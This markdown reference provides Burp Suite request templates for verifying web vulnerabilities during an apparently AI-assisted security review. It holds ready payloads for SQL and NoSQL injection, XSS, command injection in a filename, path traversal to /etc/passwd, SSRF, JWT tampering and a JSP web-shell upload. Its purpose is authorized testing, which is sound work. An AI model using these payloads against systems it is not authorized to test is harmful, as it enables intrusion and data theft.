# Burp Suite PoC Request Templates

Use these templates for every **TRUE POSITIVE** with an HTTP attack surface. Adapt host, path, auth, and payloads to the target app discovered during Graphify recon.

## Rules (MANDATORY)

1. **Craft Burp PoC before any live probe** — per `dast-verification-flow.md`.
2. **One Burp request per unique row in `### Affected endpoints`** — label `#### Instance N — METHOD /path` + fenced `http` block (Repeater-ready). **Required** even when Burp MCP/curl unavailable. HTML reports collapse each instance behind `<details>` so page length stays manageable; markdown still contains every request.
3. **Include prerequisites** — auth cookies, tokens, headers, prior steps.
4. **Mark injection points** — prefix tainted values with `§payload§` when suitable for Intruder.
5. **Never include real secrets** — use placeholders: `[SSO_TOKEN]`, `[BASIC_AUTH]`, `[API_KEY]`.
6. **Label environment** — `Host: staging.example.com` vs production; note if destructive.
7. **Expected indicators** — status code, body substring, timing, or error that confirms exploit.
8. **Skip section** — only if finding is code-only (no HTTP route): write `Burp PoC: N/A — not HTTP-exploitable; see Attack Vectors`.
9. **No sensitive infrastructure probes by default** — do not use cloud metadata IPs or internal admin hosts unless explicitly authorized.
10. **Live status row** — in the PoC metadata table, always set `Live status` to one of: `Verified in Burp`, `Verified in curl`, `Not Verified (Burp MCP unavailable; user declined curl)`, `Not Verified (no target host in code)`, `Not Verified (auth at gateway)`, `Not Verified (WAF blocked)`.

---

## Generic Template

```http
[METHOD] [PATH][?query] HTTP/1.1
Host: [TARGET_HOST]
User-Agent: Mozilla/5.0 (Security-Review)
Accept: application/json
Content-Type: application/json
[Cookie: session=[SESSION_COOKIE]]
[Authorization: Bearer [TOKEN]]
[Other-Required-Header: value]

[REQUEST BODY — JSON, form-urlencoded, or empty]
```

**Prerequisites:** [login step / token source / role required]

**Payload variation (Intruder):** `[parameter]` = `§payload§`

**Expected confirmation:** HTTP [code]; response contains `[string]` / time delay > N sec

**Burp notes:** Repeater → send unauthenticated first → then with victim session for stored XSS/IDOR.

---

## SQL Injection (GET param)

```http
GET /api/users?id=§1' OR '1'='1'--§ HTTP/1.1
Host: [TARGET_HOST]
Accept: application/json
```

**Intruder payloads:** `' OR '1'='1'--`, `' UNION SELECT NULL,username,password FROM users--`, `' AND SLEEP(5)--`

**Expected:** 200 with extra rows / 500 with SQL syntax error / 5s delay (time-based)

---

## SQL Injection (POST JSON)

```http
POST /api/search HTTP/1.1
Host: [TARGET_HOST]
Content-Type: application/json

{"query":"§test' OR 1=1--§","limit":10}
```

---

## NoSQL Injection (MongoDB operator)

```http
POST /api/internal/db/bookings HTTP/1.1
Host: [TARGET_HOST]
Authorization: Basic [BASE64_USER_PASS]
postman-key: [POSTMAN_KEY]
Content-Type: application/json

{
  "query": {
    "order_id": {"$regex": ".*"},
    "status": {"$ne": null}
  },
  "projection": {"order_id": 1, "pnr_number": 1}
}
```

**Expected:** 200 with array of booking records beyond authorized scope

---

## Reflected XSS (GET)

```http
GET /api/search?q=§<script>alert(document.domain)</script>§ HTTP/1.1
Host: [TARGET_HOST]
Accept: text/html
```

**Expected:** payload unescaped in HTML body; try event handlers if `<script>` filtered: `"><img src=x onerror=alert(1)>`

---

## Stored XSS (requires prior write)

**Step 1 — store payload:**
```http
POST /api/profile HTTP/1.1
Host: [TARGET_HOST]
Cookie: session=[SESSION]
Content-Type: application/json

{"displayName":"§');alert(1);//§"}
```

**Step 2 — trigger render (victim or self):**
```http
GET /api/cancelPage?order_id=[ORDER_ID] HTTP/1.1
Host: [TARGET_HOST]
Cookie: session=[VICTIM_SESSION]
Accept: text/html
```

---

## SSRF (URL param / JSON body)

```http
POST /api/fetch HTTP/1.1
Host: [TARGET_HOST]
Content-Type: application/json

{"url":"§https://[BURP_COLLABORATOR_OR_CONTROLLED_CANARY]/ssrf-test§"}
```

**OOB confirm:** use Burp Collaborator or a controlled canary host. Metadata endpoints (`169.254.169.254`, `metadata.google.internal`) require explicit approval.

### Blind SSRF (response not returned to attacker)

Use when the handler discards the body (`status` only), runs `@Async`, or a **worker** fetches a stored URL (`blind-ssrf-audit.md`).

```http
POST /api/webhooks/test HTTP/1.1
Host: [TARGET_HOST]
Content-Type: application/json
Authorization: Bearer [TOKEN]

{"callbackUrl":"https://[BURP_COLLABORATOR_OR_CONTROLLED_CANARY]/blind-ssrf-[VULN-ID]"}
```

**Finding text:** State **Verification technique: OOB HTTP/DNS callback**. **Firm** without callback is OK; **Confirmed** requires Collaborator/canary hit. Do not require reflected response body in PoC.

---

## IDOR / Broken Access Control

```http
GET /api/orders/§27009433439§/details HTTP/1.1
Host: [TARGET_HOST]
Accept: application/json
```

**Test matrix:** no auth → other user's ID → admin ID. Compare 200 vs 401/403.

---

## Authentication Bypass

```http
GET /api/admin/users HTTP/1.1
Host: [TARGET_HOST]
X-Forwarded-For: 127.0.0.1
```

Or missing/empty auth on protected route:
```http
GET /api/cst/order/details?order_id=§ORDER_ID§ HTTP/1.1
Host: [TARGET_HOST]
Accept: application/json
```

---

## Command Injection (filename / param)

```http
POST /api/upload HTTP/1.1
Host: [TARGET_HOST]
Content-Type: multipart/form-data; boundary=----BurpBoundary

------BurpBoundary
Content-Disposition: form-data; name="file"; filename="§test; id>.png§"
Content-Type: image/png

[binary]
------BurpBoundary--
```

---

## Path Traversal / LFI

```http
GET /api/download?file=§../../../etc/passwd§ HTTP/1.1
Host: [TARGET_HOST]
```

---

## JWT / Token Issues

```http
GET /api/protected HTTP/1.1
Host: [TARGET_HOST]
Authorization: Bearer §eyJhbGciOiJub25lI...§
```

**Tests:** alg=none, key confusion, expired token reuse, missing signature

---

## Mass Assignment / Webhook Forgery

```http
POST /api/order/status_update HTTP/1.1
Host: [TARGET_HOST]
Content-Type: application/json

{"order_id":"§ORDER_ID§","status":"CANCELLED","fulfillment_id":"§FORGED§"}
```

---

## File Upload (unrestricted type)

```http
POST /api/upload HTTP/1.1
Host: [TARGET_HOST]
Content-Type: multipart/form-data; boundary=----BurpBoundary

------BurpBoundary
Content-Disposition: form-data; name="file"; filename="shell.jsp"
Content-Type: application/octet-stream

<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>
------BurpBoundary--
```

---

## Unauthenticated Endpoint Verification (AUTH findings)

Send **without** `Cookie`, `Authorization`, or SSO headers. Used for Phase 1b live verification via Burp MCP (`send_http1_request`).

```http
GET /api/trains/v1/order/details?order_id=§ORDER_ID§ HTTP/1.1
Host: [TARGET_HOST]
User-Agent: Mozilla/5.0 (Security-Review)
Accept: application/json
Connection: close

```

**MCP call:** `user-burp` → `send_http1_request` with `usesHttps: true`, `targetPort: 443`.

**Verified in Burp / curl:**
- HTTP 2xx with business JSON/HTML (order data, PII field names, not login redirect)
- HTTP 4xx validation error **without** auth challenge (proves handler reached)

**Not Verified:**
- 401/403 auth error, login redirect, WAF block only
- Burp MCP unavailable and user declined curl — **still file full Burp PoC for manual Repeater retest**
- No external host — use `[TARGET_HOST]` in Host header

**Severity:** from `severity-calibration.md` — **not** from Verified vs Not Verified.

**Comparer test:** duplicate request with victim `Cookie:` — if both return same data → IDOR + missing auth.

---

## Burp Workflow Cheat Sheet

| Goal | Burp tool | Action |
|------|-----------|--------|
| Manual replay | Repeater | Paste raw request, tweak payload |
| Fuzz param | Intruder | Replace value with `§payload§`, load payload list |
| Blind SSRF/OOB | Collaborator | Embed collaborator URL in payload |
| Session handling | Repeater + macro | Login macro auto-refresh cookie |
| Compare access | Comparer | Response with vs without auth |
